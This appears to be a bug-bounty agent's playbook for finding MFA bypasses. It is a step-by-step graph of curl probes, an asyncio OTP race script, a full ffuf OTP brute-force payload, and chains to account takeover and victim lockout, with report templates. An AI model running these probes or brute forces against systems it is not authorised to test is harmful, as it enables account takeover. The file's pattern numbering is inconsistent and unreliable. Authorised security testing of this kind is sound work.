---
name: hunt-mfa-bypass
description: "Hunt MFA / 2FA bypass — 7 distinct patterns. (1) MFA not enforced on sensitive endpoints (password change, email change accept without MFA challenge), (2) MFA-step skip via direct navigation to post-login URL, (3) MFA-token replay (same code accepted twice), (4) brute-force the 6-digit OTP without rate limit (10^6 attempts at server speed), (5) race condition on OTP validation, (6) recovery-code dump via /api/me, (7) backup factor downgrade (SMS factor with no rate limit). Plus the chain: cookie theft + password oracle + no step-up = ATO without MFA challenge. Detection: trace auth flow in Burp, find every state transition, check if MFA is middleware-gated vs per-endpoint, check OTP entropy and rate limit on OTP-validate. Validate: attacker session reaching post-MFA state. Use when hunting auth bypass, MFA flows, chaining primitives toward ATO."
sources: hackerone_public, cve_database, nist_800_63b, public_research
report_count: 5
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "login flow has a second factor step (OTP, TOTP, SMS, push, backup codes)"
  - "/mfa, /2fa, /verify-otp, /totp, /challenge endpoints in auth flow"
  - "pre-MFA session cookie issued after password step"
  - "backup_codes or recovery_codes field in /api/me response"
requires:
  - "valid credentials for at least one account (to reach the MFA step)"
skip_if:
  - "target has no MFA/2FA feature at all"
related_skills:
  hunt-ato: "MFA bypass is a primitive; ATO is the destination"
  hunt-race-condition: "OTP race (pattern 5) needs parallel-HTTP technique"
  hunt-auth-bypass: "MFA-step-skip is auth-flow bypass at the workflow layer"
  hunt-misc: "recovery-code dump via /api/me is misc info-disclosure that chains to MFA bypass"
  security-arsenal: "OTP brute-force payload section, JWT MFA-claim replay table"
  triage-validation: "Pre-Severity Gate: standalone MFA bypass = High; chained-with-password-oracle = Critical"

## CONTEXT

- Try workflow bypasses before brute force — faster and more likely to succeed
- 7 distinct MFA bypass patterns exist; test all, not just brute-force
- MFA-step-skip (pattern 4) is the most automatable and common
- Pre-MFA cookies are the key: if they grant access to protected resources, MFA is UI-only
- OTP prefix oracle (pattern 4b) collapses 10^6 brute force to ~60 guesses
- "Remember device" cookies not bound to IP/UA = persistent ATO vector
- Cookie theft + password oracle + no step-up = ATO chain without MFA

## GRAPH

### 1. MAP_MFA_FLOW
type: act
action: "Trace the full auth flow in Burp — login, MFA challenge, post-MFA state"
run: |
  # Login with valid credentials, capture every request/response
  # Note: what cookie/token is issued BEFORE MFA? What changes AFTER?
  # Identify: /login → pre-MFA state → /mfa or /verify-otp → post-MFA state → /dashboard
note: "The pre-MFA session token is the key artifact. If it grants post-MFA access, game over"
→ 2. SKIP_MFA_STEP

### 2. SKIP_MFA_STEP
type: probe
action: "With pre-MFA session, directly access protected resources skipping the MFA page"
run: |
  # After password step, capture the pre-MFA session cookie
  curl -s -b "session=$PRE_MFA_SESSION" "https://$TARGET/dashboard" -o /tmp/mfa_skip
  curl -s -b "session=$PRE_MFA_SESSION" "https://$TARGET/api/me" -o /tmp/mfa_skip_api
  # Compare: does it return user data or redirect to /mfa?
pass: "protected resource returns user data without MFA completion" → 10. WRITE_FINDING_SKIP
fail: "redirects to /mfa or returns 401/403" → 3. OTP_REPLAY

### 3. OTP_REPLAY
type: probe
action: "Complete MFA once with a valid OTP, then reuse the same OTP on a fresh login"
run: |
  # 1. Login → complete MFA with valid OTP "123456" → success
  # 2. Logout → login again with same credentials
  # 3. Submit the same OTP "123456" again
  curl -s -X POST "https://$TARGET/api/verify-otp" \
    -H "Cookie: session=$NEW_PRE_MFA_SESSION" \
    -H "Content-Type: application/json" \
    -d '{"otp":"PREVIOUSLY_USED_OTP"}'
pass: "OTP accepted again → not invalidated after use" → 10. WRITE_FINDING_REPLAY
fail: "OTP rejected" → 4. WRONG_OTP_PROBE

### 4. WRONG_OTP_PROBE
type: probe
action: "Submit obviously wrong OTPs (000000, 123456) to check for broken or client-side-only validation"
run: |
  curl -s -X POST "https://$TARGET/api/verify-otp" \
    -H "Cookie: session=$PRE_MFA_SESSION" \
    -H "Content-Type: application/json" \
    -d '{"otp":"000000"}' -w "\n%{http_code}"
  curl -s -X POST "https://$TARGET/api/verify-otp" \
    -H "Cookie: session=$PRE_MFA_SESSION" \
    -H "Content-Type: application/json" \
    -d '{"otp":"123456"}' -w "\n%{http_code}"
pass: "200 OK or session token returned with wrong OTP → validation broken" → 10. WRITE_FINDING_BROKEN
fail: "properly rejected" → 5. PREFIX_ORACLE

### 5. PREFIX_ORACLE
type: probe
action: "Test if server validates OTP prefix-by-prefix instead of all-or-nothing (collapses to ~60 guesses)"
run: |
  # Submit short partial codes — STAY IN ONE SESSION (re-login regenerates OTP)
  for D in 0 1 2 3 4 5 6 7 8 9; do
    RESP=$(curl -s -X POST "https://$TARGET/api/verify-otp" \
      -H "Cookie: session=$PRE_MFA_SESSION" \
      -H "Content-Type: application/json" \
      -d "{\"otp\":\"$D\"}" -w "\n%{http_code}")
    echo "prefix=$D → $RESP"
  done
  # If a correct prefix gives a DIFFERENT response, walk digit-by-digit
note: "CRITICAL: never re-login between guesses — regenerates OTP, wastes prefix progress"
pass: "differential response on correct prefix" → 6. WALK_PREFIX
fail: "all responses identical" → 7. RATE_LIMIT_CHECK

### 6. WALK_PREFIX
type: extract
action: "Walk the OTP digit-by-digit using the prefix oracle (10 guesses per position)"
run: |
  # For each position: append 0-9, keep the prefix that gives 'correct' response
  # Repeat until full 6-digit code recovered
  # This collapses 10^6 to ~60 guesses — feasible in a bounded test
evidence: "recovered OTP via prefix oracle with <100 requests"
→ 10. WRITE_FINDING_PREFIX

### 7. RATE_LIMIT_CHECK
type: probe
action: "Check if OTP endpoint has rate limiting — burst 10 rapid requests"
run: |
  for i in $(seq 1 10); do
    curl -s -o /dev/null -w "%{http_code} " -X POST "https://$TARGET/api/verify-otp" \
      -H "Cookie: session=$PRE_MFA_SESSION" \
      -H "Content-Type: application/json" \
      -d "{\"otp\":\"00000$i\"}"
  done
  echo ""
  # All 200/400 with no 429 = no rate limit
pass: "no rate limit detected (no 429, no lockout)" → 8. OTP_RACE
fail: "429 or account locked after a few attempts" → 9. DEVICE_TRUST_CHECK

### 8. OTP_RACE
type: probe
action: "Race condition: fire 20-30 concurrent submissions of the SAME OTP to hit TOCTOU window"
run: |
  # Best done with Turbo Intruder single-packet / HTTP/2 streams
  python3 -c "
  import asyncio, aiohttp
  async def verify(s, otp):
      async with s.post('https://$TARGET/api/mfa/verify', json={'otp': otp}) as r:
          return r.status, await r.text()
  async def race():
      cookies = {'session': '$PRE_MFA_SESSION'}
      async with aiohttp.ClientSession(cookies=cookies) as s:
          results = await asyncio.gather(*[verify(s, '123456') for _ in range(30)])
          for status, body in results:
              print(status, body[:100])
  asyncio.run(race())
  "
pass: ">1 success among many 'already-used' → race window confirmed" → 10. WRITE_FINDING_RACE
fail: "exactly 1 success, rest rejected" → 9. DEVICE_TRUST_CHECK
note: "2 requests are NOT enough — they almost always resolve sequentially. Need 20+ parallel streams"

### 9. DEVICE_TRUST_CHECK
type: probe
action: "Test 'remember this device' cookie — is it bound to IP/UA or freely replayable?"
run: |
  # 1. Complete MFA once → capture the 'remember device' cookie
  # 2. Replay that cookie from a different IP/browser/UA
  curl -s -b "remember_device=$DEVICE_COOKIE" \
    -H "User-Agent: DifferentBrowser/1.0" \
    "https://$TARGET/dashboard"
  # Also check: response manipulation — change {"success":false} → {"success":true}
pass: "MFA skipped with replayed device cookie from different IP/UA" → 10. WRITE_FINDING_DEVICE
fail: "device cookie rejected or MFA still required" → 11. NOT_VULNERABLE

### 10. WRITE_FINDING_SKIP
type: report
severity: Critical
title: "MFA Bypass — Step Skip via Direct Navigation"
evidence:
  - "pre-MFA session cookie grants access to /dashboard or /api/me without completing MFA"
  - "response body contains user data (not a redirect to /mfa)"

### 10. WRITE_FINDING_REPLAY
type: report
severity: High
title: "MFA Bypass — OTP Not Invalidated After Use"
evidence:
  - "same OTP accepted on second login attempt"
  - "attacker who sniffs one OTP can reuse it indefinitely"

### 10. WRITE_FINDING_BROKEN
type: report
severity: Critical
title: "MFA Bypass — OTP Validation Broken or Client-Side Only"
evidence:
  - "wrong OTP (000000) accepted with 200/session token"
  - "MFA check exists only in frontend JavaScript"

### 10. WRITE_FINDING_PREFIX
type: report
severity: High
title: "MFA Bypass — OTP Prefix Oracle Reduces Brute-Force to ~60 Guesses"
evidence:
  - "differential response on correct prefix vs wrong prefix"
  - "full OTP recovered in <100 requests"

### 10. WRITE_FINDING_RACE
type: report
severity: High
title: "MFA Bypass — OTP Race Condition (TOCTOU)"
evidence:
  - ">1 successful verification from parallel submissions of the same OTP"
  - "race window allows bypass without knowing the correct OTP"

### 10. WRITE_FINDING_DEVICE
type: report
severity: High
title: "MFA Bypass — Device Trust Cookie Not Bound to Context"
evidence:
  - "remember-device cookie replayed from different IP/UA skips MFA"
  - "persistent ATO from any location with one-time cookie capture"

### 11. NOT_VULNERABLE
type: report
severity: none
action: "No MFA bypass found. Record tested patterns in brain and move on."

## PAYLOADS

### otp_brute_force
context: "Full 6-digit OTP brute-force (only with confirmed no rate limit + small keyspace)"
values: |
  ffuf -u "https://$TARGET/api/verify-otp" \
    -X POST -H "Content-Type: application/json" \
    -H "Cookie: session=$PRE_MFA_SESSION" \
    -d '{"otp":"FUZZ"}' \
    -w <(seq -w 000000 999999) \
    -fc 400,429 -t 5

### response_manipulation
context: "Client-side-only MFA check — intercept and modify response"
values: |
  # In Burp: enter wrong OTP → capture response
  # Change {"success":false} → {"success":true} (or 401 → 200)
  # Forward → if app proceeds → client-side only MFA check

## VALIDATION

Before reporting, answer:
1. **What can the attacker DO?** Must reach post-MFA state: protected resource data, session token, or admin access. "MFA step can be skipped" without proof of access = incomplete.
2. **What does the victim LOSE?** Must be: account takeover, access to protected data, or persistent session without MFA. Generic "MFA is weak" = not sufficient.
3. **Can it be reproduced in 10 minutes?** Must have: exact pre-MFA cookie capture → specific bypass step → proof of post-MFA access. No timing-dependent luck.

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| MFA step skip + cookie theft (XSS/session fixation) | hunt-ato | ATO without ever facing OTP challenge |
| OTP race confirmed | hunt-race-condition | Parallel-HTTP escalation for deterministic bypass |
| No rate limit on OTP + password oracle | hunt-ato | Credential stuff → brute OTP → persistent ATO (Critical) |
| Recovery codes in /api/me response | hunt-misc → hunt-ato | IDOR/XSS exfils backup codes → MFA bypass → ATO |
| Pre-MFA cookie + no step-up on password change | hunt-ato | Change password without MFA → lock victim out permanently |
